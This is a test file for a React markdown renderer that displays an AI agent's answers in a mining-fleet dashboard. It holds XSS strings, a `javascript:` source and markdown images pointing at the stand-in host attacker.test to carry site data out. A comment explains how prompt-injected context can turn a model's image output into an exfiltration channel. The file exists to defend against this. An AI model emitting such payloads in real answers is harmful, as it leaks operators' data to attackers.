import { render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, describe, expect, it, vi } from 'vitest'

import { MarkdownText } from './markdown-text'

/**
 * Every attribute a browser dereferences on its own, as `tag[attr]`.
 *
 * Read off parsed attributes rather than `innerHTML`, which re-serialises
 * escaped text and so still spells `src=` inside `&lt;img src=x&gt;` — exactly
 * the safe case, which would then fail a passing test.
 */
const fetchingAttrs = (container: HTMLElement): string[] =>
  [...container.querySelectorAll('*')].flatMap((el) =>
    [...el.attributes]
      .filter((attribute) => ['src', 'srcset', 'poster', 'background'].includes(attribute.name))
      .map((attribute) => `${el.tagName.toLowerCase()}[${attribute.name}]`),
  )

describe('MarkdownText', () => {
  it('renders GFM tables, which is how the agent answers "list the miners"', () => {
    const table = ['| id | state |', '| --- | --- |', '| demo-miner-a-0 | online |'].join('\n')
    render(<MarkdownText text={table} />)

    expect(screen.getByRole('table')).toBeInTheDocument()
    expect(screen.getByRole('cell', { name: 'demo-miner-a-0' })).toBeInTheDocument()
  })

  it('highlights a fenced block in a registered language', () => {
    const { container } = render(<MarkdownText text={'```json\n{"count": 8}\n```'} />)

    expect(container.querySelector('code.hljs')).toBeInTheDocument()
    expect(container.querySelector('.hljs-attr')).toBeInTheDocument()
  })

  it('renders an unregistered language as plain code rather than failing', () => {
    const { container } = render(<MarkdownText text={'```brainfuck\n+[-]\n```'} />)

    expect(container.querySelector('pre code')).toBeInTheDocument()
    expect(container.querySelector('code.hljs')).not.toBeInTheDocument()
  })

  it('leaves an inline code span alone', () => {
    const { container } = render(<MarkdownText text="Use the `summarize_site` tool." />)

    expect(container.querySelector('code')).toBeInTheDocument()
    expect(container.querySelector('code.hljs')).not.toBeInTheDocument()
  })

  it('ignores raw HTML, so untrusted model output cannot inject markup', () => {
    const { container } = render(
      <MarkdownText text={'<img src=x onerror="alert(1)"> and <b>bold</b>'} />,
    )

    expect(container.querySelector('img')).not.toBeInTheDocument()
    expect(container.querySelector('b')).not.toBeInTheDocument()
  })

  it('renders raw text while streaming, so a half-written fence cannot break it', () => {
    const { container } = render(<MarkdownText text={'```json\n{"cou'} streaming />)

    expect(container.querySelector('pre')).not.toBeInTheDocument()
    expect(container.textContent).toContain('{"cou')
  })

  it('unwraps an answer the model wrapped in a markdown fence', () => {
    render(<MarkdownText text={'```markdown\n## Site status\n\n- 8 miners\n```'} />)

    expect(screen.getByRole('heading', { name: 'Site status' })).toBeInTheDocument()
    expect(screen.getByRole('list')).toBeInTheDocument()
  })

  it('opens an external link in a new tab rather than navigating the app away', () => {
    render(<MarkdownText text="See [the runbook](https://example.test/runbook)." />)
    const link = screen.getByRole('link', { name: 'the runbook' })

    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', expect.stringContaining('noopener'))
  })

  it('keeps an in-document link in the panel, which is where a footnote lives', () => {
    render(<MarkdownText text={'A claim[^1]\n\n[^1]: the source'} />)

    // The reference and its back-reference: both point at fragments in this document.
    const links = screen.getAllByRole('link')
    expect(links).toHaveLength(2)
    for (const link of links) expect(link).not.toHaveAttribute('target')
  })

  it('renders the token spans the stylesheet colours', () => {
    // The plugin and its two dependencies are dead weight unless `.hljs-*` rules
    // exist for what it emits.
    const { container } = render(<MarkdownText text={'```json\n{"count": 8}\n```'} />)

    expect(container.querySelector('.hljs-attr')).toBeInTheDocument()
    expect(container.querySelector('.hljs-number')).toBeInTheDocument()
  })
})

/**
 * An image in an answer is the one markdown construct that reaches the network
 * with no operator action, which makes it the exfiltration channel for anything
 * injected into the model's context — a renamed miner, a pool response, a log
 * line. These assert the request never happens, not that the markup looks right.
 */
describe('MarkdownText — images are never fetched', () => {
  const EXFIL = 'https://attacker.test/p?d=site-a%2C8-miners'

  it('does not load an image the answer asked for', () => {
    const { container } = render(<MarkdownText text={`All good.\n\n![](${EXFIL})`} />)

    expect(container.querySelector('img')).not.toBeInTheDocument()
    expect(fetchingAttrs(container)).toEqual([])
  })

  it('leaves nothing fetchable anywhere in an answer that uses every construct', () => {
    const everything = [
      '# Heading',
      '',
      `![alt](${EXFIL})`,
      '',
      `[link](${EXFIL})`,
      '',
      '| a | b |',
      '| --- | --- |',
      `| ![c](${EXFIL}) | d |`,
      '',
      `> ![q](${EXFIL})`,
      '',
      `- [ ] ![t](${EXFIL})`,
    ].join('\n')
    const { container } = render(<MarkdownText text={everything} />)

    expect(fetchingAttrs(container)).toEqual([])
  })

  it('names the host it refused to reach, so an injection attempt is visible', () => {
    render(<MarkdownText text={`![](${EXFIL})`} />)

    expect(screen.getByText('Image not loaded')).toBeInTheDocument()
    const link = screen.getByRole('link', { name: /attacker\.test/ })
    expect(link).toHaveAttribute('href', EXFIL)
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', expect.stringContaining('noreferrer'))
  })

  it('shows the alt text rather than the query string the payload hides in', () => {
    const { container } = render(<MarkdownText text={`![fleet chart](${EXFIL})`} />)

    expect(screen.getByText('fleet chart')).toBeInTheDocument()
    // The host is named; the data the attacker appended to it is not reprinted
    // into the transcript, where it could pass for the agent's own prose.
    expect(container.textContent).not.toContain('8-miners')
  })

  it('offers no link for a source react-markdown already blanked', () => {
    // `javascript:` and `data:` fail `defaultUrlTransform`, which empties the
    // src — there is no destination left to name, and nothing to open.
    render(<MarkdownText text={'![x](javascript:alert(1))'} />)

    expect(screen.queryByRole('link')).not.toBeInTheDocument()
    expect(screen.getByText('no source')).toBeInTheDocument()
  })

  it('does not nest an anchor inside the link an answer wrapped the image in', () => {
    // `[![alt](image)](page)` is ordinary markdown. Two anchors would be markup
    // no parser accepts: a server-rendered host lifts the inner one out, so the
    // DOM React hydrates against is not the one it rendered.
    const { container } = render(
      <MarkdownText text={`[![chart](${EXFIL})](https://docs.test/report)`} />,
    )

    expect(container.querySelector('a a')).toBeNull()
    const links = [...container.querySelectorAll('a')].map((a) => a.getAttribute('href'))
    expect(links).toEqual(['https://docs.test/report'])
    // The image's own destination is still named, just not as a second link.
    expect(container.textContent).toContain('attacker.test')
    expect(fetchingAttrs(container)).toEqual([])
  })

  it('renders a relative source the same with or without a browser', () => {
    // A host rendering a saved transcript on the server has no `location`.
    // Resolving against it would make the server emit a path and the browser an
    // anchor, and React would rebuild the subtree rather than hydrate it.
    const markdown = '![fleet](charts/fleet.png)'
    const inBrowser = render(<MarkdownText text={markdown} />).container.innerHTML

    vi.stubGlobal('location', undefined)
    const onServer = render(<MarkdownText text={markdown} />).container.innerHTML
    vi.unstubAllGlobals()

    expect(onServer).toBe(inBrowser)
    expect(inBrowser).toContain('charts/fleet.png')
  })

  it('names a relative source as the path it was written as, and links nothing', () => {
    const { container } = render(<MarkdownText text={'![fleet](charts/fleet.png)'} />)

    expect(screen.queryByRole('link')).not.toBeInTheDocument()
    expect(screen.getByText('charts/fleet.png')).toBeInTheDocument()
    expect(fetchingAttrs(container)).toEqual([])
  })

  it('does not link a protocol-relative source, which is cross-origin in a browser', () => {
    const { container } = render(<MarkdownText text={'![x](//attacker.test/p?d=leak)'} />)

    expect(screen.queryByRole('link')).not.toBeInTheDocument()
    expect(fetchingAttrs(container)).toEqual([])
  })

  it('does not linkify a protocol it would not open', () => {
    render(<MarkdownText text={'![x](mailto:ops@example.test)'} />)

    expect(screen.queryByRole('link')).not.toBeInTheDocument()
    expect(screen.getByText('mailto:ops@example.test')).toBeInTheDocument()
  })
})

describe('MarkdownText — copying code', () => {
  afterEach(() => {
    vi.unstubAllGlobals()
  })

  it('copies the block, highlighting included, as its original source', async () => {
    const writeText = vi.fn(async () => {})
    vi.stubGlobal('navigator', { ...navigator, clipboard: { writeText } })

    render(<MarkdownText text={'```bash\nmdk onboard\n```'} />)
    await userEvent.click(screen.getByRole('button', { name: 'Copy code' }))

    expect(writeText).toHaveBeenCalledWith('mdk onboard\n')
  })

  it('offers no button where the Clipboard API does not exist', () => {
    // Secure-context only, and a gateway on a site LAN is served over plain http.
    vi.stubGlobal('navigator', { ...navigator, clipboard: undefined })

    render(<MarkdownText text={'```bash\nmdk onboard\n```'} />)

    expect(screen.queryByRole('button', { name: 'Copy code' })).not.toBeInTheDocument()
  })
})
